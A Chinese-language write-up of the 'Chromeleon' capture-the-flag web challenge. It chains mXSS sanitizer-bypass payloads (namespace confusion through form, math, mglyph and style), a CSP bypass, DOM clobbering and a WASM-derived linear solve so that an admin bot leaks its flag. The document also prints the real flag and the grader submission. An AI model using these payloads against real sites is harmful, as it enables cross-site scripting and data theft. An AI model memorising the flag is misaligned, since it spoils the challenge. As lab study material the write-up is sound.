# Chromeleon Writeup

## 题目信息

- 题目名称：Chromeleon
- 类型：Web
- 分值：887.12PT
- 环境：单容器 SVG 贴纸画廊 + 管理员 Bot
- 目标：让管理员 Bot 在浏览器中读取 `/admin/flag`，并将内容回传到举报报告页

最终 Flag：

```text
flag{wND3KNntM9oOpj5N353C58KK8rIBX8H8}
```

Grader 验证结果：

```json
{"passed":true,"flag":"flag{wND3KNntM9oOpj5N353C58KK8rIBX8H8}"}
```

---

## 1. 题目与附件

附件包含：

```text
TICKET-4092.eml
examples/benign.svg
```

举报工单邮件给出的关键提示：

- 草稿限制 64 KiB，预览前会对序列化后的标记再次解析。
- 每个队列转换只能使用一次，并且有时间限制；proof、nonce 或顺序错误时静默失败，返回看起来正常的响应。
- 审核分为多轮，第一轮对页面进行 attestation，第二轮由第一轮完全校验后报告页出现的新 nonce 授权。
- 只有审核者的浏览器上下文才能推进队列，使用 curl 重放请求会被拒绝。
- 管理员 flag 从审核上下文读取，报告输出每个条目上限 256 字节。
- 健康检查：`GET /health` 返回 `{"ok":true}`。
- 提交接口：`POST /submit`，JSON 为 `{"answer":"<flag>"}`。
- 重要提示：**preview pipeline is an HTML round trip, not an XML round trip.**

---

## 2. 前端与接口梳理

### 2.1 前端资源

入口页面：

```text
/static/app.e0f30b12.js
/static/review.wasm
```

管理员审核页会使用：

```text
/static/studio.e53704b0.js
```

`app.js` 中暴露了主要业务流程：

| 接口 | 作用 |
|---|---|
| `POST /api/upload` | 上传 SVG，返回 `sticker_id`、`edit_token` |
| `POST /api/sticker/{id}` | 带 `X-Edit-Token` 更新草稿内容 |
| `POST /api/report` | 举报草稿，返回 `report_id`、`owner_token`、`trigger` |
| `GET /api/report/{rid}` | 带 `X-Owner-Token` 获取报告状态、nonce 和 challenge |
| `POST /api/report/{rid}/trigger` | 请求 Bot 进行下一阶段审核 |
| `/preview/{rid}` | 预览处理后的 SVG |
| `/admin/workflow` | Bot 浏览器上下文提交工作流证明 |
| `/admin/flag` | Bot 读取 flag 的接口 |
| `/api/collect` | Bot 将读取结果回传到报告 |
| `/submit` | 提交 flag |

注意 `POST /api/upload` 的实际请求体是前端 `JSON.stringify(svg)` 后的字符串，但 `Content-Type` 被覆盖为 `image/svg+xml`。

### 2.2 报告状态结构

`GET /api/report/{rid}` 返回：

```json
{
  "status": "pending",
  "nonce": "...",
  "collected": 0,
  "trigger": {
    "t": 1798335960,
    "n": "...",
    "h": "x-t..."
  },
  "challenge": {
    "stage": 1,
    "token": "...",
    "b": [24 个整数]
  }
}
```

状态流转：

```text
pending -> processed -> sealed -> collected
```

对应阶段：

```text
stage 1 -> stage 2 -> stage 3
```

### 2.3 预览页 CSP 与关键属性

预览页的 CSP 允许：

```text
script-src http://<host>/static/studio.e53704b0.js 'nonce-...' 'wasm-unsafe-eval'
style-src 'self' 'unsafe-inline'
img-src 'self' data:
connect-src 'self'
```

预览页核心结构：

```html
<div id="stage"
     data-k="..."
     data-h="x-w..."
     data-t="..."
     data-m="...">
  ...处理后的 SVG...
</div>
<button id="approve">Approve &amp; publish</button>
```

`data-m` 会随审核阶段由服务端自动变化：

| 阶段 | `data-m` |
|---|---|
| stage 1 | `a(rid)` |
| stage 2 | `b(rid, nonce)` |
| stage 3 | `c(rid, nonce)` |

其中 `a`、`b`、`c` 都是 `review.wasm` 根据输入生成的 8 位 hex 证明。

---

## 3. 漏洞一：HTML 解析往返导致 mXSS

### 3.1 标签白名单

服务端对 SVG 做 HTML 解析、清洗与重新序列化。实测允许的标签非常有限：

- HTML 命名空间：`a`、`br`、`div`、`form`、`img`、`span`、`style`、`title`
- SVG 命名空间：`svg`、`g`、`defs`、`symbol`、`use`、`path`、`rect`、`circle`、`ellipse`、`line`、`polyline`、`polygon`、`text`、`tspan`、`title`、`desc`、`style`、`pattern`、`linearGradient`、`radialGradient`、`stop`、`clipPath`、`mask`、`filter`、`feGaussianBlur`、`feMerge`、`feMergeNode`、`feOffset`、`foreignObject`
- MathML 命名空间：`math`、`mglyph`、`mtext`

`<input>`、`<button>`、`<select>`、`<textarea>`、`<script>` 等标签会被清洗掉。

### 3.2 mXSS 载荷

利用 HTML / SVG / MathML 命名空间差异，可以让被清洗器视为文本的 `<input>`、`<script>` 在浏览器二次解析时变成真实 HTML 元素。

核心载荷结构：

```html
<svg xmlns='http://www.w3.org/2000/svg'>
  <img src='x'>
  <form id='__wf_stage2'>
    <math><mtext></form><form><mglyph><style></math>
    <input name='n' value='...'>
    <input name='b' value='...'>
    <input name='w' value='...'>
    <script src='/static/studio.e53704b0.js?...'></script>
```

原理：

1. 清洗阶段 `<style>` 处于 HTML rawtext 上下文，后面的 `<input>`、`<script>` 被当成纯文本保留。
2. 序列化后浏览器重新解析时，嵌套 `<form>` 非法被丢弃。
3. `<mglyph>` 进入 MathML 命名空间，`<style>` 也不再按 HTML rawtext 处理。
4. `</math>` 闭合后，后续 `<input>`、`<script>` 成为真实的 HTML 元素。
5. `<img src='x'>` 用于让 SVG 解析提前 breakout，使后续 `form/div` 进入 HTML 命名空间。

### 3.3 注入 studio.js

预览页 CSP 只允许同源脚本：

```text
/static/studio.e53704b0.js
```

由于 CSP 路径匹配会忽略查询字符串，可以通过 mXSS 注入：

```html
<script src='/static/studio.e53704b0.js?i=<rid>&m=<m>&t=<kproof>&x=<nonce>&b=<BHex>&w=<wlist>'></script>
```

这样管理员 Bot 打开举报预览页时，会加载合法的 `studio.js`，并在 Bot 的浏览器上下文中执行审核逻辑。

---

## 4. 漏洞二：WASM 证明与模 2897 线性方程

### 4.1 review.wasm 的 step 函数

`/static/review.wasm` 导出：

```text
memory
step(ptr, len)
```

输入写入内存地址 `1024`，调用 `step(1024, len)`，输出从地址 `4096` 开始读取。

常用证明：

```text
a rid
b rid nonce
c rid nonce
g rid trigger_n trigger_t
w rid nonce
G rid proof
x rid nonce
H rid proof
k rid m
4 rid k y flag
```

### 4.2 V 证明结构

管理员审核脚本会调用：

```text
V <stage> <rid> <x> <bHex> <w0> ... <w23>
```

`func1` 中的校验逻辑：

1. 参数总数必须为 29。
2. `stage` 为单字符阶段号。
3. `bHex` 必须是 96 位十六进制，解析成 24 个 16 位整数：

   ```text
   B[0..23]
   ```

4. 24 个 `w` 必须全部在 `0..8` 之间。
5. 使用 `rid`、`x`、`stage` 和固定常量推导：
   - 24 × 24 矩阵 `M`
   - 24 个系数 `R`
6. 校验：

```text
B[m] = R[m] * Σ(M[m][j] * w[j]) mod 2897
```

报告 API 的 `challenge.b` 正好就是这 24 个模 2897 余数。需要求出隐藏的 `w`。

### 4.3 直接从 WASM 内存提取矩阵

无需完整反编译 WASM，可以调用 `step` 并读取其栈内存。

发送一条 dummy 合法小 `w` 的 `V` 指令，让 WASM 执行到矩阵生成阶段：

```text
V <stage> <rid> <x> 000...000 <w0..w23>
```

该 WASM 的栈帧基址为：

```text
e = 61232
```

关键数组位置：

```text
R     在 e + 256
M     在 e + 352，每行 24 个 int32，行跨度 96 字节
```

读取 `R` 与 `M` 后，构造：

```text
A[m][j] = R[m] * M[m][j] mod 2897
```

对模 2897 做高斯消元，解出 `w`。2897 是素数，可直接用费马小定理求逆元。

实测一组解：

```text
w = 1,8,3,5,6,0,1,6,6,8,5,4,8,8,4,0,6,0,6,2,5,7,5,3
```

代入 `V` 后返回以 `1` 开头，证明有效。

### 4.4 BHex 编码

将 `B[0..23]` 每个值格式化为 4 位十六进制并拼接：

```js
const BHex = B.map(v => v.toString(16).padStart(4, "0")).join("");
```

长度正好为 96 个 hex 字符。

---

## 5. 三阶段审核流程

### 5.1 阶段 1

初始状态为 `pending`。

服务端 `data-m = a(rid)`。

计算：

```text
m = a(rid)
t = k(rid, m)
x = challenge.token
BHex = 24 个 challenge.b 的 4 位 hex 拼接
w1 = 求解 V(stage=1, rid, x, BHex) 得到的 w
```

构造 mXSS 载荷，注入：

```html
<script src='/static/studio.e53704b0.js?i=<rid>&m=<m>&t=<t>&x=<x>&b=<BHex>&w=<w1list>'></script>
```

触发审核：

```http
POST /api/report/<rid>/trigger
X-Owner-Token: <owner_token>
<trigger.h>: <trigger.n>
X-WF-Trig: g(rid, trigger.n, trigger.t)
```

成功后状态：

```text
pending -> processed
```

### 5.2 阶段 2

服务端将 `data-m` 设为：

```text
m = b(rid, nonce)
```

更新草稿，注入 `__wf_stage2` 表单：

```html
<form id='__wf_stage2'>
  <input name='n' value='<nonce>'>
  <input name='b' value='<BHex>'>
  <input name='w' value='<w2list>'>
</form>
```

表单中的 `n` 必须等于当前 nonce，`b` 必须是 96 位 hex，`w` 是 24 个整数。

注入脚本：

```html
<script src='/static/studio.e53704b0.js?i=<rid>&m=<bProof>&t=<kProof>&x=<nonce>'>
```

触发 follow-up 审核：

```http
POST /api/report/<rid>/trigger
X-Owner-Token: <owner_token>
X-WF-V2N: w(rid, nonce)
X-WF-Trig: G(rid, v2n)
```

成功后状态：

```text
processed -> sealed
```

### 5.3 阶段 3

服务端将 `data-m` 设为：

```text
m = c(rid, nonce)
```

更新草稿，注入 `__wf_stage3` 表单：

```html
<form id='__wf_stage3'>
  <input name='s' value='<nonce>'>
  <input name='b' value='<BHex>'>
  <input name='w' value='<w3list>'>
</form>
```

注意阶段 3 的字段名是 `s`，不是 `n`。

同时通过 DOM clobbering 构造：

```html
<a id='__wf_cfg'></a>
<a id='__wf_cfg' name='sink' href='/api/collect'></a>
```

这样：

```js
window.__wf_cfg
// => HTMLCollection（两个 id 为 __wf_cfg 的元素）

window.__wf_cfg.sink
// => 第二个 <a id="__wf_cfg" name="sink">

window.__wf_cfg.sink.href
// => http://<host>/api/collect
```

满足 `studio.js` 中的检查：

```js
const A = window.__wf_cfg;
const v = A && A.sink && A.sink.href;
const _ = new URL(v, location.origin);
_.origin === location.origin && _.pathname === "/api/collect";
```

触发最终审核：

```http
POST /api/report/<rid>/trigger
X-Owner-Token: <owner_token>
X-WF-V3S: x(rid, nonce)
X-WF-Trig: H(rid, v3s)
```

Bot 随后执行：

1. `POST /admin/workflow`，获取一次性读取凭证。
2. 带凭证请求 `/admin/flag`，得到 flag 及响应头 `X-C`、`X-H`、`X-N`。
3. 计算：

   ```text
   z = 4 rid k y flag
   ```

4. 向 `/api/collect` 提交：

   ```json
   {
     "rid": "<rid>",
     "d": "<flag>",
     "collect_token": "<X-C>",
     "z": "<proof>"
   }
   ```

5. 请求头中包含从 `/admin/flag` 响应获取的 `X-H: X-N`。

成功后状态：

```text
sealed -> collected
```

报告页出现 flag：

```html
<section id="results">
  <pre class="row">flag{wND3KNntM9oOpj5N353C58KK8rIBX8H8}</pre>
</section>
```

---

## 6. 最终结果

举报页读取到：

```text
flag{wND3KNntM9oOpj5N353C58KK8rIBX8H8}
```

提交到 grader：

```http
POST /submit
Content-Type: application/json

{"answer":"flag{wND3KNntM9oOpj5N353C58KK8rIBX8H8}"}
```

响应：

```json
{"passed":true,"flag":"flag{wND3KNntM9oOpj5N353C58KK8rIBX8H8}"}
```

---

## 7. 关键代码与脚本

本地利用过程中生成的脚本位于：

```text
E:\harmess工作区\chromeleon\live\
├── app.js                 # 前端主逻辑
├── review.wasm            # 证明与工作量校验 WASM
├── proof.js               # 调用 wasm step 的 Node 辅助脚本
├── race1.js               # 早期阶段 1 试验脚本
├── build_stage1.js        # 阶段 1 载荷构造与更新
├── stage1_fixed.svg       # 阶段 1 注入载荷
├── stage2_build.js        # 阶段 2 表单载荷构造与更新
├── stage2_payload.svg     # 阶段 2 注入载荷
├── stage3_build.js        # 阶段 3 表单 + DOM clobber 载荷构造与更新
├── stage3_payload.svg     # 阶段 3 注入载荷
└── ...
```

### 7.1 WASM step 调用辅助

```js
const fs = require("fs");

const wasmBuf = fs.readFileSync("review.wasm");

async function main() {
  const { instance } = await WebAssembly.instantiate(wasmBuf, {});
  const ex = instance.exports;
  const mem = new Uint8Array(ex.memory.buffer);
  const enc = new TextEncoder();

  function step(input) {
    const b = enc.encode(input);
    mem.fill(0, 1024, 3072);
    mem.set(b, 1024);
    const n = ex.step(1024, b.length);
    let out = "";
    for (let i = 0; i < n; i++) {
      out += String.fromCharCode(mem[4096 + i]);
    }
    return out;
  }

  console.log(step("a f037ad7f97d55bdd"));
}
```

### 7.2 模 2897 高斯消元核心

```js
const MOD = 2897;

function mod(a) {
  a %= MOD;
  return a < 0 ? a + MOD : a;
}

function modPow(a, e) {
  let r = 1;
  a = mod(a);
  while (e) {
    if (e & 1) r = (r * a) % MOD;
    a = (a * a) % MOD;
    e >>= 1;
  }
  return r;
}

function solveLinear(A, b) {
  const n = 24;
  const M = A.map((row, i) => [...row.map(mod), mod(b[i])]);

  for (let col = 0; col < n; col++) {
    let pivot = -1;
    for (let r = col; r < n; r++) {
      if (M[r][col] !== 0) {
        pivot = r;
        break;
      }
    }
    if (pivot < 0) throw new Error("singular matrix");

    [M[col], M[pivot]] = [M[pivot], M[col]];

    const inv = modPow(M[col][col], MOD - 2);
    for (let c = col; c <= n; c++) {
      M[col][c] = (M[col][c] * inv) % MOD;
    }

    for (let r = 0; r < n; r++) {
      if (r === col) continue;
      const factor = M[r][col];
      if (!factor) continue;
      for (let c = col; c <= n; c++) {
        M[r][c] = mod(M[r][c] - factor * M[col][c]);
      }
    }
  }

  return M.map((row) => row[n]);
}
```

### 7.3 阶段 1 载荷示例

```html
<svg xmlns='http://www.w3.org/2000/svg'>
  <img src='x'>
  <form>
    <math><mtext></form><form><mglyph><style></math>
    <script src='/static/studio.e53704b0.js?i=<rid>&m=a(rid)&t=k(rid,m)&x=<challenge.token>&b=<BHex>&w=<w1list>'></script>
```

### 7.4 阶段 2 载荷示例

```html
<svg xmlns='http://www.w3.org/2000/svg'>
  <img src='x'>
  <form id='__wf_stage2'>
    <math><mtext></form><form><mglyph><style></math>
    <input name='n' value='<nonce>'>
    <input name='b' value='<BHex>'>
    <input name='w' value='<w2list>'>
    <script src='/static/studio.e53704b0.js?i=<rid>&m=b(rid,nonce)&t=k(rid,m)&x=<nonce>'></script>
```

### 7.5 阶段 3 载荷示例

```html
<svg xmlns='http://www.w3.org/2000/svg'>
  <img src='x'>
  <form id='__wf_stage3'>
    <math><mtext></form><form><mglyph><style></math>
    <input name='s' value='<nonce>'>
    <input name='b' value='<BHex>'>
    <input name='w' value='<w3list>'>
    <a id='__wf_cfg'></a>
    <a id='__wf_cfg' name='sink' href='/api/collect'></a>
    <script src='/static/studio.e53704b0.js?i=<rid>&m=c(rid,nonce)&t=k(rid,m)&x=<nonce>'></script>
```

---

## 8. 完整利用链总结

```text
上传 SVG
  ↓
服务端 HTML 解析 + 白名单清洗 + 序列化
  ↓
form + math + mtext + mglyph + style 触发 mXSS
  ↓
注入真实 <input> 控件和 CSP 允许的 studio.js
  ↓
读取 review.wasm 栈内存中的 M、R 矩阵
  ↓
求解模 2897 线性方程组，恢复隐藏的 w
  ↓
阶段 1：注入脚本并触发审核 -> processed
  ↓
阶段 2：注入 #__wf_stage2 表单并触发审核 -> sealed
  ↓
阶段 3：注入 #__wf_stage3 表单 + DOM clobber window.__wf_cfg
  ↓
Bot 调用 /admin/flag 读取 flag，并 POST 到 /api/collect
  ↓
举报页读取 flag -> collected
  ↓
POST /submit 提交成功
```

核心考点：

1. HTML/SVG/MathML 命名空间差异导致的 mXSS。
2. CSP 允许同源静态脚本，可注入 `studio.js` 作为审核流程执行器。
3. 从 WASM 栈内存泄露矩阵，求解模 2897 线性方程。
4. 三阶段队列与一次性 proof/nonce 机制。
5. 通过 DOM clobbering 构造 `window.__wf_cfg.sink.href`，将结果导向 `/api/collect`。
